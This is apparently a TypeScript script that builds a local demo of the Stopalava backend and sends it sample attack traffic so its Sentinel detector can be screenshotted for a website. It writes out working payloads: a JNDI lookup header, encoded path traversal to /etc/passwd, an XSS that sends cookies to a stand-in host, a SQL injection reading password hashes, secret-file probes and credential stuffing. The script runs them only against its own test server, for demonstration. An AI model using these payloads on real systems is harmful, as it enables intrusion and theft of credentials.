/**
 * Captures the product screenshots used on the homepage (site/shots/) from a real, running
 * Stopalava: a demo schema with row level security, real data, and real attack requests that
 * Sentinel really inspects, detects and blocks. Nothing on these images is mocked.
 *
 *   PG_BIN_DIR=/usr/lib/postgresql/16/bin npx tsx scripts/site-screenshots.ts
 *
 * Needs a local PostgreSQL (TEST_ADMIN_DATABASE_URL, default postgres@127.0.0.1:5432) and
 * the bundled Chromium. Writes WebP files and prints the threat report it captured.
 */
import { mkdir, writeFile } from 'node:fs/promises';
import path from 'node:path';
import { chromium } from 'playwright';
import sharp from 'sharp';
import { freshServer } from '../test/integration/helpers.js';

const OUT = path.resolve('site/shots');
const RAW = process.env.SHOTS_RAW_DIR ?? '';

const s = await freshServer('stopalava_site_shots', {
  TRUST_PROXY: 'true',
  FUNCTIONS_DIR: '/tmp/stopalava-site-shots-functions',
});
await s.ctx.db.query(`
  CREATE TABLE public.teams (
    id uuid PRIMARY KEY DEFAULT gen_random_uuid(),
    name text NOT NULL,
    created_at timestamptz NOT NULL DEFAULT now()
  );
  CREATE TABLE public.members (
    team_id uuid NOT NULL REFERENCES public.teams(id) ON DELETE CASCADE,
    user_id uuid NOT NULL,
    role text NOT NULL DEFAULT 'member' CHECK (role IN ('owner', 'admin', 'member')),
    PRIMARY KEY (team_id, user_id)
  );
  CREATE TABLE public.projects (
    id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
    team_id uuid NOT NULL REFERENCES public.teams(id) ON DELETE CASCADE,
    name text NOT NULL,
    created_at timestamptz NOT NULL DEFAULT now()
  );
  CREATE TABLE public.tasks (
    id bigint GENERATED ALWAYS AS IDENTITY PRIMARY KEY,
    project_id bigint NOT NULL REFERENCES public.projects(id) ON DELETE CASCADE,
    title text NOT NULL,
    status text NOT NULL DEFAULT 'todo' CHECK (status IN ('todo', 'doing', 'done')),
    priority smallint NOT NULL DEFAULT 2 CHECK (priority BETWEEN 1 AND 3),
    estimate_hours numeric(5,1)
  );
  CREATE INDEX ON public.members (user_id);
  CREATE INDEX ON public.projects (team_id);
  CREATE INDEX ON public.tasks (project_id);
  ALTER TABLE public.teams ENABLE ROW LEVEL SECURITY;
  ALTER TABLE public.members ENABLE ROW LEVEL SECURITY;
  ALTER TABLE public.projects ENABLE ROW LEVEL SECURITY;
  ALTER TABLE public.tasks ENABLE ROW LEVEL SECURITY;
  CREATE FUNCTION public.my_teams() RETURNS SETOF uuid LANGUAGE sql STABLE SECURITY DEFINER SET search_path = ''
    AS $$ SELECT team_id FROM public.members WHERE user_id = auth.uid() $$;
  CREATE POLICY "members read their teams" ON public.teams FOR SELECT TO authenticated
    USING (id IN (SELECT public.my_teams()));
  CREATE POLICY "members read their team" ON public.members FOR SELECT TO authenticated
    USING (team_id IN (SELECT public.my_teams()));
  CREATE POLICY "team projects" ON public.projects FOR ALL TO authenticated
    USING (team_id IN (SELECT public.my_teams())) WITH CHECK (team_id IN (SELECT public.my_teams()));
  CREATE POLICY "team tasks" ON public.tasks FOR ALL TO authenticated
    USING (project_id IN (SELECT id FROM public.projects WHERE team_id IN (SELECT public.my_teams())))
    WITH CHECK (project_id IN (SELECT id FROM public.projects WHERE team_id IN (SELECT public.my_teams())));
  GRANT SELECT, INSERT, UPDATE, DELETE ON public.teams, public.members, public.projects, public.tasks TO authenticated;

  WITH t AS (INSERT INTO public.teams (name) VALUES ('Northwind Labs') RETURNING id)
  INSERT INTO public.projects (team_id, name) SELECT id, p FROM t, unnest(ARRAY['Mobile app', 'Billing', 'Onboarding']) p;
  INSERT INTO public.tasks (project_id, title, status, priority, estimate_hours) VALUES
    (1, 'Passkey sign-in on iOS', 'doing', 2, 6),
    (1, 'Offline cache for task lists', 'todo', 2, 12),
    (1, 'Push notifications for mentions', 'todo', 2, 8),
    (2, 'Stripe webhook for failed payments', 'done', 1, 4),
    (2, 'Invoice PDFs in private storage', 'doing', 2, 5.5),
    (2, 'Proration on plan change', 'todo', 2, 7),
    (3, 'Magic-link sign-up', 'done', 1, 3),
    (3, 'Team invitations by email', 'doing', 2, 4.5),
    (3, 'Realtime presence in the editor', 'todo', 2, 10);
`);
await s.ctx.schema.load();
await s.app.listen({ port: 0, host: '127.0.0.1' });
const base = `http://127.0.0.1:${(s.app.server.address() as { port: number }).port}`;
const anon = await s.ctx.jwt.anonKey;
const service = await s.ctx.jwt.serviceKey;

// Real traffic, then real attacks, from documentation addresses (RFC 5737).
const hit = (p: string, ip: string, init: RequestInit = {}) =>
  fetch(base + p, {
    ...init,
    headers: { apikey: anon, 'x-forwarded-for': ip, ...(init.headers as Record<string, string>) },
  }).then((r) => r.status);
const json = { 'content-type': 'application/json' };
for (let i = 0; i < 12; i++) await hit('/rest/v1/tasks?select=id,title&status=eq.todo', '198.51.100.7');
// Credential stuffing: one address, many accounts. Sentinel blocks it after 15 failures.
for (let i = 0; i < 16; i++)
  await hit('/auth/v1/token?grant_type=password', '198.51.100.200', {
    method: 'POST',
    headers: json,
    body: JSON.stringify({ email: `user${i}@example.com`, password: 'Winter2026!' }),
  });
// A scanner mapping the API.
for (const p of ['/.env', '/.git/config', '/wp-login.php', '/phpmyadmin/', '/server-status'])
  await hit(p, '192.0.2.77');
// Injection attempts.
await hit('/rest/v1/tasks', '203.0.113.9', { headers: { 'user-agent': '${jndi:ldap://x.example/a}' } });
await hit('/storage/v1/object/public/assets/..%252f..%252f..%252fetc%252fpasswd', '203.0.113.24');
await hit('/rest/v1/projects', '203.0.113.51', {
  method: 'POST',
  headers: json,
  body: JSON.stringify({ name: '<script>fetch("//x.example/?c="+document.cookie)</script>' }),
});
await hit(
  "/rest/v1/tasks?title=eq.x'/**/UNION/**/SELECT/**/email,encrypted_password/**/FROM/**/auth.users--",
  '203.0.113.24',
);
await new Promise((r) => setTimeout(r, 1500));

const report = await fetch(`${base}/sentinel/v1/report`, { headers: { apikey: service } }).then((r) => r.json());
console.log(JSON.stringify(report, null, 2).slice(0, 4000));

// Studio, signed in with the service key.
const browser = await chromium.launch();
const page = await browser.newPage({ viewport: { width: 1360, height: 860 }, deviceScaleFactor: 2 });
await page.goto(`${base}/studio/`);
await page.getByRole('button', { name: 'Use an access token or the service key' }).click();
await page.fill('input[name=key]', service);
await page.click('button[type=submit]');
await page.waitForSelector('h1:has-text("Overview")');
await page.waitForLoadState('networkidle');

async function go(route: string) {
  await page.goto(`${base}/studio/#/${route}`);
  await page.waitForSelector('.page-header h1, .empty, .split');
  await page.waitForLoadState('networkidle');
  await page.waitForTimeout(400);
}
async function save(name: string, buf: Buffer) {
  if (RAW) await writeFile(path.join(RAW, `${name}.png`), buf);
  await sharp(buf)
    .resize({ width: 1600, withoutEnlargement: true })
    .webp({ quality: 82 })
    .toFile(path.join(OUT, `${name}.webp`));
  console.log('wrote', name);
}
await mkdir(OUT, { recursive: true });

await go('tables/tasks');
await page.waitForSelector('table.grid tbody tr');
await save('studio-table-editor', await page.screenshot());

await go('sql');
await page.locator('.cm-content, textarea').first().click();
await page.keyboard.press('ControlOrMeta+A');
await page.keyboard.type(
  "select p.name as project,\n       count(*) filter (where t.status <> 'done') as open_tasks,\n       sum(t.estimate_hours) as hours\nfrom tasks t join projects p on p.id = t.project_id\ngroup by p.name\norder by open_tasks desc;",
);
await page.keyboard.press('ControlOrMeta+Enter');
await page.waitForSelector('table.grid tbody tr');
await page.waitForTimeout(300);
await save('studio-sql-editor', await page.screenshot());

await go('security');
await page.waitForSelector('h2:has-text("Posture audit")');
await save('sentinel-security-center', await page.screenshot());
// The events table: heading plus the nine most recent events.
const heading = page.locator('h2:has-text("Recent security events")');
await heading.scrollIntoViewIfNeeded();
const top = (await heading.boundingBox())!;
const rows = page.locator('h2:has-text("Recent security events") + * tbody tr');
const tenth = (await rows.nth(Math.min(8, (await rows.count()) - 1)).boundingBox())!;
const first = (await rows.first().boundingBox())!;
await save(
  'sentinel-events',
  await page.screenshot({
    clip: { x: first.x - 16, y: top.y - 16, width: first.width + 32, height: tenth.y + tenth.height - top.y + 18 },
  }),
);

await browser.close();
await s.close();
